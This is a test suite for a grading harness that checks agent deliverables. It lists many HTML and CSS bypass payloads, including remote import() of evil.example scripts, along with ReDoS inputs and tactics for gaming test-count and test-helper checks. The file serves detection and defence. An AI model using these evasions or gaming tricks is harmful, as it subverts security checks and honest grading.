        btn.onclick = function(){ var li = document.createElement("li"); li.textContent = "x"; li.classList.add("item"); li.setAttribute("data-k", "1"); li.style.color = "red"; document.getElementById("list").appendChild(li); };
        document.querySelectorAll(".b").forEach(function(e){ e.classList.toggle("on"); });
        var other = document.querySelector(".b"); other.addEventListener("click", function(){}); other.innerHTML = "<b>x</b>";
        document.body.appendChild(document.createElement("div"));
        document.title = "t"; window.requestAnimationFrame(function(){});
      }
      if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
    </script></body></html>`);
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
    put(dir, "index.html", '<html><body><script>document.querySelector("#nope").textContent="x"</script></body></html>');
    assert.equal((await one(dir, "web.load")).verdict, "fail"); // a missing #id is still null
  });
});

test("web.load: pathological script tags do not blow up the parent; inline amplification is capped", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", "<script ".repeat(60000));
    const t0 = Date.now();
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "fail");
    assert.ok(Date.now() - t0 < 5000, "inliner must be linear");
  });
  await withTempDir(async (dir) => {
    put(dir, "big.js", "//" + "x".repeat(1_500_000));
    put(dir, "index.html", '<html><body>' + '<script src="big.js"></script>'.repeat(5) + "</body></html>");
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "fail");
  });
});

test("a throwing check is unavailable for itself only; the other checks still run", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/c.txt", "Clause 1: " + "x".repeat(20));
    put(dir, "memo.json", memo([{ clause: "1", quote: "x".repeat(15) }]));
    // template whose getter throws makes web.load blow up inside the runner, not inside the check's own try/catch
    const template = { get entryFile() { throw new Error("boom"); } };
    const { results } = await runPublicChecks({ template, snapshotDir: dir, requiredCheckIds: ["web.load", "legal.pinpoint_inputs"] });
    assert.equal(results[0].verdict, "unavailable");
    assert.equal(results[1].verdict, "pass");
  });
});

test("legal.pinpoint_inputs: oversized clause is a normal failure, not a runner crash", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/c.txt", "Clause 1 text text text");
    put(dir, "memo.json", memo([{ clause: "9".repeat(800_000), quote: "text text text text" }]));
    const r = await one(dir, "legal.pinpoint_inputs");
    assert.equal(r.verdict, "fail");
    assert.equal(r.errorCode, "LEGAL_SOURCE");
  });
});

test("user-side checks run last (web.load before code.tests_workspace)", () => {
  assert.deepEqual(executionOrder(["code.tests_workspace", "legal.pinpoint_inputs", "web.load"]), [1, 2, 0]);
});

// ---- OW5 fix round 2 ----
const HELPER_TEST = "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './calc.mjs';\ntest('add', () => assert.equal(add(2, 3), 5));\n";
const ADD_USING_UTIL = "import { plus } from './util.mjs';\nexport const add = (a, b) => plus(a, b);\n";

test("code.tests_workspace: honest agent writes the patched file outside in/ and leaves unchanged siblings in in/", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.mjs", "export const add = (a, b) => a - b;\n"); // the buggy original
    put(dir, "in/util.mjs", "export const plus = (a, b) => a + b;\n"); // unchanged sibling the fixed file imports
    put(dir, "in/calc.test.mjs", HELPER_TEST);
    put(dir, "calc.mjs", ADD_USING_UTIL); // deliverable: only the changed file
    const r = await one(dir, "code.tests_workspace");
    assert.equal(r.verdict, "pass", r.detail);
    fs.rmSync(path.join(dir, "calc.mjs")); // nothing delivered: the buggy in/ original must not be enough
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "fail");
  });
});

test("code.tests_workspace: a helper under in/tests/ is protected; a changed copy fails, an identical one is fine", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/tests/helper.mjs", "export const expected = 5;\n");
    put(dir, "in/calc.test.mjs", "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './calc.mjs';\nimport { expected } from './tests/helper.mjs';\ntest('add', () => assert.equal(add(2, 3), expected));\n");
    put(dir, "calc.mjs", "export const add = (a, b) => a + b;\n");
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "pass");
    put(dir, "tests/helper.mjs", "export const expected = 5;\n");
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "pass");
    put(dir, "tests/helper.mjs", "export const expected = 0;\n");
    put(dir, "calc.mjs", "export const add = () => 0;\n");
    const r = await one(dir, "code.tests_workspace");
    assert.equal(r.verdict, "fail");
    assert.equal(r.errorCode, "CODE_REGRESSION");
  });
});

test("code.tests_workspace: tests registered by an imported module do not satisfy minTests", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.test.mjs", "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './calc.mjs';\nimport './extra.mjs';\ntest('add', () => assert.equal(add(2, 3), 5));\n");
    put(dir, "calc.mjs", "export const add = (a, b) => a + b;\n");
    put(dir, "extra.mjs", "import test from 'node:test';\ntest('e1', () => {});\ntest('e2', () => {});\ntest('e3', () => {});\n");
    assert.equal((await one(dir, "code.tests_workspace", { minTests: 1 })).verdict, "pass");
    assert.equal((await one(dir, "code.tests_workspace", { minTests: 2 })).verdict, "fail");
  });
});

test("code.tests_workspace: a deliverable directory at a user test path is a failure, not unavailable", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.test.mjs", WS_TEST);
    put(dir, "src/calc.mjs", GOOD);
    put(dir, "calc.test.mjs/x", "y");
    const r = await one(dir, "code.tests_workspace");
    assert.equal(r.verdict, "fail");
    assert.equal(r.errorCode, "CODE_REGRESSION");
  });
});

test("web.load: more honest-page APIs are inert; local src with query/unquoted is inlined; too many scripts fail", async () => {
  await withTempDir(async (dir) => {
    put(dir, "a.js", "document.getElementById('go').textContent = 'ran';");
    put(dir, "index.html", `<html><body><button id=go>x</button><div id=box></div><script src=a.js></script><script src="a.js?v=1"></script><script>
      var b = document.getElementById("box");
      b.querySelector(".x").textContent = "y"; b.parentElement; b.style.setProperty("color", "red");
      document.getElementsByClassName("c").length; b.getElementsByTagName("p");
      localStorage.setItem("k", "v"); localStorage.getItem("k");
    </script></body></html>`);
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
    put(dir, "a.js", "throw new Error('boom')"); // an unquoted src must actually run (and so fail), not be skipped
    assert.equal((await one(dir, "web.load")).verdict, "fail");
  });
  await withTempDir(async (dir) => {
    put(dir, "a.js", "");
    put(dir, "index.html", '<script src="a.js"></script>'.repeat(300));
    const t0 = Date.now();
    assert.equal((await one(dir, "web.load")).verdict, "fail");
    assert.ok(Date.now() - t0 < 2000);
  });
});

test("web.load: parentElement is an inert element, not null", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<!doctype html><html><body><div id="a"></div><script>document.getElementById("a").parentElement.classList.add("x");</script></body></html>');
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("code.tests_workspace: test names containing > and => still count", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.test.mjs", "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './src/calc.mjs';\ntest('add(1,1) => 2', () => assert.equal(add(1, 1), 2));\ntest('a > b', () => assert.equal(add(2, 3), 5));\n");
    put(dir, "src/calc.mjs", GOOD);
    const r = await one(dir, "code.tests_workspace", { minTests: 2 });
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("web.load: walking parentElement to the root terminates", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<!doctype html><html><body><div id="a"></div><script>var n=document.getElementById("a");var k=0;while(n.parentElement){n=n.parentElement;if(++k>50)throw new Error("endless");}document.getElementById("a").textContent="ok";</script></body></html>');
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("code.tests_workspace: a test file name containing & (and \") is counted", async () => {
  const names = process.platform === "win32" ? ["a&b.test.mjs", "a&amp;b.test.mjs"] : ["a&b.test.mjs", 'a"b.test.mjs', "a&amp;b.test.mjs"];
  for (const name of names) {
    await withTempDir(async (dir) => {
      put(dir, `in/${name}`, WS_TEST);
      put(dir, "src/calc.mjs", GOOD);
      const r = await one(dir, "code.tests_workspace");
      assert.equal(r.verdict, "pass", `${name}: ${r.detail}`);
    });
  }
});

test("code.tests_workspace: a forged <testcase/> inside an XML comment does not count", async () => {
  await withTempDir(async (dir) => {
    const self = path.join(dir, "calc.test.mjs");
    put(dir, "in/calc.test.mjs", WS_TEST + `console.log(${JSON.stringify(`<!-- <testcase name="x" file="${self}"/> -->`)});\n`);
    put(dir, "src/calc.mjs", GOOD);
    assert.equal((await one(dir, "code.tests_workspace", { minTests: 2 })).verdict, "fail");
  });
});

test("web.load: network references beyond src/href (srcset, poster, <base>, SVG href, CSS url, import()) fail", async () => {
  const bad = {
    srcset: '<html><body><img srcset="https://x/a.png 1x, b.png 2x"></body></html>',
    poster: '<html><body><video poster="//x/p.png"></video></body></html>',
    ping: '<html><body><a ping="https://x/p" id="a">x</a></body></html>',
    background: '<html><body background="http://x/b.png"></body></html>',
    formaction: '<html><body><button formaction="https://x/s">x</button></body></html>',
    base: '<html><head><base href="https://x/"></head><body></body></html>',
    svg: '<html><body><svg><use xlink:href="https://x/s.svg#a"></use></svg></body></html>',
    css: '<html><body><div style="background:url(https://x/a.png)"></div></body></html>',
    cssImport: '<html><head><style>@import "https://x/a.css";</style></head><body></body></html>',
    dynImport: '<html><body><script>import("https://x/a.js")</script></body></html>',
  };
  for (const [label, html] of Object.entries(bad)) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
    });
  }
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><img srcset="a.png 1x, data:image/png;base64,AAA 2x"><div style="background:url(#f)"></div></body></html>');
    assert.equal((await one(dir, "web.load")).verdict, "pass");
  });
});

test("web.load / web.action ignore non-JS <script> types (ld+json), run module/JS types", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><div id="a"></div><script type="application/ld+json">{"a":1}</script><script type="text/javascript">document.getElementById("a");</script></body></html>');
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("inlineLocalScripts: data-src does not hide the real src", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><div id="a"></div><script data-src="lazy" src="a.js"></script></body></html>');
    put(dir, "a.js", 'document.getElementById("a");');
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("web.load: a throwing timer registered by a promise job fails", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><script>Promise.resolve().then(function(){ setTimeout(function(){ null.x }, 1) })</script></body></html>');
    assert.equal((await one(dir, "web.load")).verdict, "fail");
  });
});

test("legal.pinpoint_inputs: quote must sit inside the cited clause; unrelated oversize input is ignored", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/c.txt", "Clause 1\nAlpha text is here.\nClause 2\nBeta text is over here.");
    put(dir, "memo.json", memo([{ clause: "1", quote: "Beta text is over here." }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
    put(dir, "memo.json", memo([{ clause: "2", quote: "Beta text is over here." }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "pass");
    put(dir, "in/big.txt", "x".repeat(3 * 1024 * 1024));
    put(dir, "in/bin.dat", "a\0b");
    put(dir, "memo.json", memo([{ clause: "2", source: "c.txt", quote: "Beta text is over here." }]));
    const r = await one(dir, "legal.pinpoint_inputs");
    assert.equal(r.verdict, "pass", r.detail);
    put(dir, "memo.json", memo([{ clause: "2", source: "big.txt", quote: "Beta text is over here." }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
  });
});

test("legal.pinpoint_inputs: an inline cross-reference does not end the clause; headings are line-anchored", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/c.txt", "see Clause 5 below.\nClause 3\nSubject to Clause 5, the Supplier shall indemnify the Customer.\nClause 5\nOther text is here and long.");
    put(dir, "memo.json", memo([{ clause: "3", quote: "the Supplier shall indemnify the Customer" }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "pass");
    put(dir, "memo.json", memo([{ clause: "3", quote: "Other text is here and long." }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
  });
});

test("web.load: data-* look-alike attributes, new URL(), and prose are not network references", async () => {
  const good = [
    '<html><body><div data-background="https://x/a" data-poster="//x/p" data-ping="http://x"></div></body></html>',
    '<html><body><script>function URL(s) { this.s = s; } var u = new URL("https://x/a");</script></body></html>',
    // prose import("https://...") is a deliberate false fail since round 4 (raw whole-document import( scan)
    '<html><body><p>Docs: url(https://x/a) and import(x)</p></body></html>',
  ];
  for (const html of good) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "pass", `${html}: ${r.detail}`);
    });
  }
});

test("web.load: more network vectors fail (input/track/frame src, imagesrcset, unquoted srcset, image-set, entities, tabs, backslashes)", async () => {
  const bad = [
    '<html><body><input type="image" src="https://x/a.png"></body></html>',
    '<html><body><video><track src="//x/t.vtt"></video></body></html>',
    '<html><body><iframe src="https://x/"></iframe></body></html>',
    '<html><head><link rel="preload" as="image" imagesrcset="https://x/a.png 1x"></head><body></body></html>',
    "<html><body><img srcset=https://x/a.png></body></html>",
    '<html><head><style>div{background:image-set("https://x/a.png" 1x)}</style></head><body></body></html>',
    '<html><body><img src="&#104;ttps://x/a.png"></body></html>',
    '<html><body><img src="ht&Tab;tps://x/a.png"></body></html>',
    '<html><body><img src="ht\ttps://x/a.png"></body></html>',
    '<html><body><img src="\\\\x/a.png"></body></html>',
  ];
  for (const html of bad) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "fail", `${html}: ${r.detail}`);
    });
  }
});

test("web.load: <script> type is read from the type attribute only; inlined scripts keep their type", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><div id="a"></div><script data-x=" type=text/plain">document.getElementById("zz");</script></body></html>');
    assert.equal((await one(dir, "web.load")).verdict, "fail"); // it is a classic script and runs
  });
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><div id="a"></div><script type="text/plain" src="a.txt"></script></body></html>');
    put(dir, "a.txt", "throw new Error('not js');");
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

// ---- fix round 2: one HTML tokenizer for every consumer; legal clause headings with decoration -----------------------

test("web.load: browser-parity tokenizer closes the N-1/N-2/N-3/N-4 bypasses (all fail)", async () => {
  const page = (body) => `<html><body><div id="a"></div>${body}</body></html>`;
  const cases = {
    "unquoted apostrophe hides img src": [page("<img alt=it's src=https://x/a.png><p>ok</p>")],
    "src then unquoted apostrophe": [page("<img src=https://x/a.png title=it's>")],
    "unquoted apostrophe hides throwing script": [page(`<script data-x=it's>throw new Error("boom")</script>`)],
    "quoted > in attr: local throwing src still inlined": [page(`<script data-x="a>b" src="x.js"></script>`), `throw new Error("boom");`],
    "quoted > in attr: local src import()": [page(`<script data-x="a>b" src="x.js"></script>`), `import("https://x/evil.js");`],
    "srcdoc literal img": [page(`<iframe srcdoc="<img src='https://x/a.png'>"></iframe>`)],
    "srcdoc entity-encoded img": [page(`<iframe srcdoc="&lt;img src='https://x/a.png'&gt;"></iframe>`)],
    "srcdoc nested too deep": [page([1, 2, 3, 4].reduce((x) => `<iframe srcdoc="${x.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}"></iframe>`, "<p>x</p>"))],
    "svg feImage href": [page(`<svg><filter><feImage href="https://x/a.png"/></filter></svg>`)],
    "svg any-element xlink:href": [page(`<svg><image xlink:href="https://x/a.png"/></svg>`)],
    "srcset comma entity": [page(`<img srcset="a.png 1x&#44;https://x/b.png 2x">`)],
    "undecodable entity in src": [page(`<img src="&unknownref;x.png">`)],
    "css escape in url()": [page(`<style>div{background:url(\\68ttps://x/a.png)}</style>`)],
    "css escape in function name": [page(`<style>div{background:u\\72l(https://x/a.png)}</style>`)],
    "css escape in @import": [page(`<style>@\\69mport "https://x/a.css";</style>`)],
    "css escape in style attr": [page(`<div style="background:u\\72l(https://x/a.png)"></div>`)],
    "entity-encoded script type still runs import()": [page(`<script type="text/&#106;avascript">import("https://x/e.js")</script>`)],
    "unknown entity type treated as JS": [page(`<script type="&bogus;">throw new Error("x")</script>`)],
    "</script > end tag does not hide code": [page(`<script>import("https://x/e.js")</script >`)],
    "entity-encoded meta refresh": [page(`<meta http-equiv="&#114;efresh" content="0;url=https://x/">`)],
    "unterminated attribute quote": [page(`<img src="a.png>`)],
  };
  for (const [label, [html, js]] of Object.entries(cases)) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      if (js) put(dir, "x.js", js);
      assert.equal((await one(dir, "web.load")).verdict, "fail", label);
    });
  }
});

test("web.load: tokenizer keeps honest pages passing (apostrophes, > in values, module src, links, local srcset)", async () => {
  const ok = [
    [`<html><body><p title="it's">It's fine</p><div id="a"></div><script>document.getElementById("a").textContent="x";</script></body></html>`],
    [`<html><body><div id="a" data-x="a>b"></div><script data-x="a>b">document.getElementById("a");</script ></body></html>`],
    [`<html><body><div id="a"></div><script type="module" src="m.js"></script></body></html>`, `document.getElementById("a");`],
    [`<html><body><a href="https://example.com/">link</a><img srcset="a.png 1x, b.png 2x"><style>.a{color:red}</style></body></html>`],
    [`<html><body><iframe srcdoc="&lt;p&gt;hi&lt;/p&gt;"></iframe><p>url(https://x)</p></body></html>`],
  ];
  for (const [html, js] of ok) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      if (js) put(dir, "m.js", js);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "pass", `${html}: ${r.detail}`);
    });
  }
});

test("legal.pinpoint_inputs: decorated headings resolve; wrapped refs do not cut; TOC + body passes", async () => {
  const Q = "the Supplier shall indemnify the Customer against all losses.";
  const pass = {
    "lab_legal Page n: Clause x:": ["Master agreement.\nPage 1: Definitions.\nPage 3: Clause 7.1: Termination requires thirty (30) days prior written notice.\n", "7.1", "Termination requires thirty (30) days prior written notice."],
    "markdown ##": [`## Clause 3 Indemnity\n${Q}\n## Clause 4\nX`, "3", Q],
    "bold": [`**Clause 3** Indemnity\n${Q}`, "3", Q],
    "list numbering": [`1. Clause 3 - Indemnity\n${Q}`, "3", Q],
    "form feed page start": [`Intro\n\fClause 3\n${Q}`, "3", Q],
    "NBSP": [`Clause\u00a03\n${Q}`, "3", Q],
    "TOC first, body second": [`Contents\nClause 3 Indemnity\nClause 4 Liability\n\nClause 3 Indemnity\n${Q}\nClause 4 Liability\nX`, "3", Q],
    "inline Subject to Clause 5": [`Clause 3\nSubject to Clause 5, ${Q}\nClause 5\nOther.`, "3", `Subject to Clause 5, ${Q}`],
    "wrapped Clause 5, line": [`Clause 3\nThe Supplier shall, subject to\nClause 5, indemnify the Customer against all losses.\nClause 5\nY`, "3", "indemnify the Customer against all losses."],
    "trailing dot heading == 3": [`Clause 3. Indemnity\n${Q}\nClause 4. X`, "3", Q],
    "CRLF": [`Clause 3\r\n${Q}\r\nClause 4\r\nOther.`, "3", Q],
  };
  const fail = {
    "3 is not 3.2": [`Clause 3.2 ${Q}`, "3", Q],
    "quote in the next clause": [`Clause 3\nOther text here.\nClause 4\n${Q}`, "3", Q],
    "wrapped Clause 5, is not a heading of clause 5": [`Clause 3\nsubject to\nClause 5, ${Q}\nClause 5\nOther.`, "5", Q],
  };
  for (const [exp, table] of [["pass", pass], ["fail", fail]]) {
    for (const [label, [text, clause, quote]] of Object.entries(table)) {
      await withTempDir(async (dir) => {
        put(dir, "in/source.txt", text);
        put(dir, "memo.json", memo([{ clause, page: 1, quote }]));
        const r = await one(dir, "legal.pinpoint_inputs");
        assert.equal(r.verdict, exp, `${label}: ${r.detail}`);
      });
    }
  }
});

// ---- fix round 3: tokenizer parity with browsers (R2-1), linear regexes (R2-2), script/CSS gaps (R2-3), headings (R2-4) ----

const E3 = "https://evil.example/x.png";
const M3 = "https://evil.example/m.js";
const B3 = (s) => `<!doctype html><html><head><title>t</title></head><body><div id="a">x</div>${s}</body></html>`;
const runWeb = async (c) => {
  const files = typeof c === "string" ? { "index.html": c } : { "index.html": c.html, ...c.files };
  return withTempDir(async (dir) => {
    for (const [k, v] of Object.entries(files)) put(dir, k, v);
    return one(dir, "web.load");
  });
};

test("web.load: reviewer R2-1/R2-3 probes (each one fetches or runs code in Chrome) all fail", async () => {
  const bad = {
    "abrupt comment <!-->": B3(`<!--><img src="${E3}"><!-- -->`),
    "abrupt comment <!--->": B3(`<!---><img src="${E3}"><!-- -->`),
    "comment ends --!>": B3(`<!-- a --!><img src="${E3}"><!-- -->`),
    "</ bogus comment then <title>": B3(`</ <title><img src="${E3}"></title>`),
    "noscript comment desync": B3(`<noscript><!--</noscript><img src="${E3}">--></noscript>`),
    "svg style breakout": B3(`<svg><style><img src="${E3}"></style></svg>`),
    "svg title breakout": B3(`<svg><title><img src="${E3}"></title></svg>`),
    "svg script entity import": B3(`<svg><script>/* &#42;/ import(&quot;${M3}&quot;) /* */</script></svg>`),
    "title VT tag name": B3(`<title\u000b><img src="${E3}"></title>`),
    "script NBSP type=text/plain": B3(`<script\u00a0type=text/plain><img src="${E3}"></script>`),
    "</script NBSP> hides import": B3(`<script>//</script\u00a0>\nimport("${M3}")\n</script>`),
    "script double escape": B3(`<script><!--<script></script>\nimport("${M3}")\n--></script>`),
    "type text/jscript": B3(`<script type="text/jscript">import("${M3}")</script>`),
    "type text/livescript": B3(`<script type="text/livescript">throw new Error("x")</script>`),
    "type text/javascript1.5": B3(`<script type="text/javascript1.5">throw new Error("x")</script>`),
    "type application/x-javascript": B3(`<script type="application/x-javascript">throw new Error("x")</script>`),
    "type text/ecmascript": B3(`<script type="text/ecmascript">throw new Error("x")</script>`),
    "@import with a comment": B3(`<style>@import/**/"${E3}";</style>`),
    "local src with a body is still inlined": { files: { "x.js": `import("${M3}")` }, html: B3(`<script src="x.js">/**/</script>`) },
    "inlined </SCRIPT> hides import": { files: { "x.js": `//</SCRIPT>\nimport("${M3}")` }, html: B3(`<script src="x.js"></script>`) },
    "inlined </SCRIPT> hides throw": { files: { "x.js": `//</SCRIPT>\nthrow new Error("boom")` }, html: B3(`<script src="x.js"></script>`) },
    "img src after plaintext-free bogus end tag </1>": B3(`</1 <img src="${E3}">`),
    "uppercase IMG SRC": B3(`<IMG SRC=${E3}>`),
    "slash between attributes": B3(`<img/alt="a"/src=${E3}>`),
    "src = value with blanks": B3(`<img src =  ${E3}>`),
    "tab/newline before src value": B3(`<img src=\n"${E3}">`),
    "NUL before the URL": B3(`<img src=\u0000${E3}>`),
    "backslashes": B3(`<img src="\\\\evil.example/x.png">`),
    "link stylesheet": `<!doctype html><html><head><link rel="stylesheet" href="${E3}"></head><body><div id="a">x</div></body></html>`,
    "link rel=alternate stylesheet": `<!doctype html><html><head><link rel="alternate stylesheet" href="${E3}"></head><body><div id="a">x</div></body></html>`,
    "link rel=manifest": `<!doctype html><html><head><link rel="manifest" href="${E3}"></head><body><div id="a">x</div></body></html>`,
    "link icon external": `<!doctype html><html><head><link rel="icon" href="${E3}"></head><body><div id="a">x</div></body></html>`,
    "link without rel": `<!doctype html><html><head><link href="${E3}"></head><body><div id="a">x</div></body></html>`,
    "svg use external": B3(`<svg><use href="${E3}#a"/></svg>`),
    "external fetch inside a comment (raw scan is deliberately conservative)": B3(`<!-- <img src="${E3}"> -->`),
    "meta refresh": `<!doctype html><html><head><meta http-equiv="refresh" content="60"></head><body><div id="a">x</div></body></html>`,
  };
  for (const [label, c] of Object.entries(bad)) {
    const r = await runWeb(c);
    assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
  }
});

test("web.load: honest pages still pass (Bootstrap-like, inline SVG icons, external <a href>, data: icon, canonical, svg <a>)", async () => {
  const good = {
    "bootstrap-like": B3(`<nav class="navbar navbar-expand-lg"><a class="navbar-brand" href="https://example.com">Brand</a><button class="btn btn-primary" type="button" data-bs-toggle="collapse" aria-expanded="false">Menu</button></nav><a href="https://github.com/x/y" target="_blank" rel="noopener">GitHub</a><script>document.getElementById("a").textContent="ok";</script>`),
    "inline svg icon": B3(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 16 16" width="16" height="16" aria-hidden="true"><title>Close</title><use href="#i-close" xlink:href="#i-close"/><path d="M1 1L15 15"/></svg>`),
    "svg style block": B3(`<svg viewBox="0 0 10 10"><style>.c{fill:red}</style><circle class="c" cx="5" cy="5" r="4"/></svg>`),
    "link icon data:": `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3C/svg%3E"><title>t</title></head><body><div id="a">x</div></body></html>`,
    "link canonical + alternate": `<!doctype html><html><head><link rel="canonical" href="https://example.com/"><link rel="alternate" hreflang="fr" href="https://example.com/fr"><title>t</title></head><body><div id="a">x</div></body></html>`,
    "svg a xlink:href external": B3(`<svg><a xlink:href="https://example.com"><text>x</text></a></svg>`),
    "a href with &amp; query": B3(`<a href="https://example.com/?a=1&amp;b=2">x</a>`),
    "local img with &amp;": B3(`<img src="img.png?w=1&amp;h=2" alt="">`),
    "attribute without value": B3(`<input id="b" disabled required><label for="b">it's</label>`),
    "inert markup inside a comment": B3(`<!-- <p>old</p> <img src="local.png"> -->`),
    "script with </div> string": B3(`<script>const s = "<div>" + "</div>"; document.getElementById("a").textContent = s;</script>`),
    "uppercase SCRIPT": B3(`<SCRIPT>document.getElementById("a").textContent="x"</SCRIPT>`),
    "json-ld": B3(`<script type="application/ld+json">{"@context":"https://schema.org","url":"https://example.com"}</script>`),
    "local x.js with a src and no body": { files: { "x.js": `document.getElementById("a");` }, html: B3(`<script src="x.js"></script>`) },
    "inlined </script> in a string stays inert": { files: { "x.js": `var s = "</SCRIPT>"; document.getElementById("a");` }, html: B3(`<script src="x.js"></script>`) },
  };
  for (const [label, c] of Object.entries(good)) {
    const r = await runWeb(c);
    assert.equal(r.verdict, "pass", `${label}: ${r.detail}`);
  }
});

test("timing: hostile markup / CSS shapes finish fast (no quadratic or exponential regexes)", async () => {
  const shapes = {
    "link tags without >": "<link ".repeat(100000),
    "unterminated comments": "<!--".repeat(100000),
    "src= pairs": "src=".repeat(100000),
    "url( openers": "<style>" + "url(".repeat(100000) + "</style>",
    "@import openers": "<style>" + "@import ".repeat(100000) + "</style>",
    "CSS comment openers": "<style>" + "/*a".repeat(100000) + "</style>",
    "id/handler lookalikes": '<a onx="'.repeat(50000),
    "entity openers": "&#1".repeat(100000),
    "whitespace after name": "<img src" + " ".repeat(500000),
  };
  for (const [label, body] of Object.entries(shapes)) {
    const t = Date.now();
    await runWeb(B3(body)); // verdict irrelevant; it must return (fail closed) quickly
    assert.ok(Date.now() - t < 4000, `${label}: ${Date.now() - t} ms`);
  }
  const t2 = Date.now();
  assert.equal((await runWeb(B3("<p>x</p>".repeat(100000)))).verdict, "pass");
  assert.ok(Date.now() - t2 < 4000);
});

test("legal.pinpoint_inputs: ReDoS-shaped heading lines are linear; a heading after them is still found", async () => {
  const Q = "the Supplier shall indemnify the Customer against all losses.";
  const lines = {
    "10000 hashes": "#".repeat(10000),
    "60 hashes": "#".repeat(60),
    "hash runs": "# ".repeat(5000),
    "numbering": "1.".repeat(20000),
    "quotes": "> ".repeat(20000),
    "stars": "**".repeat(20000),
    "underscores": "__".repeat(20000),
    "page prefixes": "Page 1: ".repeat(10000),
    "mixed": "#> **1.".repeat(5000),
    "long number": "Clause " + "1.".repeat(20000),
    "blanks": " \t".repeat(20000) + "x",
  };
  for (const [label, line] of Object.entries(lines)) {
    await withTempDir(async (dir) => {
      put(dir, "in/c.txt", `${line}\nClause 3: Fees\n${Q}\n`);
      put(dir, "memo.json", memo([{ clause: "3", quote: Q }]));
      const t = Date.now();
      const r = await one(dir, "legal.pinpoint_inputs");
      assert.ok(Date.now() - t < 1000, `${label}: ${Date.now() - t} ms`);
      assert.equal(r.verdict, "pass", `${label}: ${r.detail}`);
    });
  }
});

test("legal.pinpoint_inputs: 'Clause N shall ...' body lines are not headings; Clause 3-Title / Clause 3 Title are", async () => {
  const Q = "the Supplier shall indemnify the Customer against all losses.";
  const cases = [
    ["body line 'Clause 3 shall' does not take over clause 3", `Clause 3: Payment\nFees are due.\nClause 5: Termination\nEither party may end it.\nClause 3 shall survive termination.\n${Q}\n`, "3", "fail"],
    ["... nor cut clause 5", `Clause 3: Payment\nFees are due.\nClause 5: Termination\nEither party may end it and\nClause 3 shall survive termination.\n${Q}\n`, "5", "pass"],
    ["Clause 3 Termination", `Clause 3 Termination\n${Q}\n`, "3", "pass"],
    ["Clause 3-Title", `Clause 3-Title\n${Q}\n`, "3", "pass"],
    ["Clause 3 en dash", `Clause 3\u2013Title\n${Q}\n`, "3", "pass"],
    ["Clause 3 - Title", `Clause 3 - Title\n${Q}\n`, "3", "pass"],
    ["Clause 3 (a)", `Clause 3 (Fees)\n${Q}\n`, "3", "pass"],
    ["Clause 3 and", `Clause 1: A\nx\nClause 3 and 4 apply.\n${Q}\n`, "3", "fail"],
    ["lab_legal Page 3: Clause 7.1:", `Page 1: Definitions.\nPage 3: Clause 7.1: ${Q}\n`, "7.1", "pass"],
  ];
  for (const [label, text, clause, exp] of cases) {
    await withTempDir(async (dir) => {
      put(dir, "in/c.txt", text);
      put(dir, "memo.json", memo([{ clause, quote: Q }]));
      const r = await one(dir, "legal.pinpoint_inputs");
      assert.equal(r.verdict, exp, `${label}: ${r.detail}`);
    });
  }
});

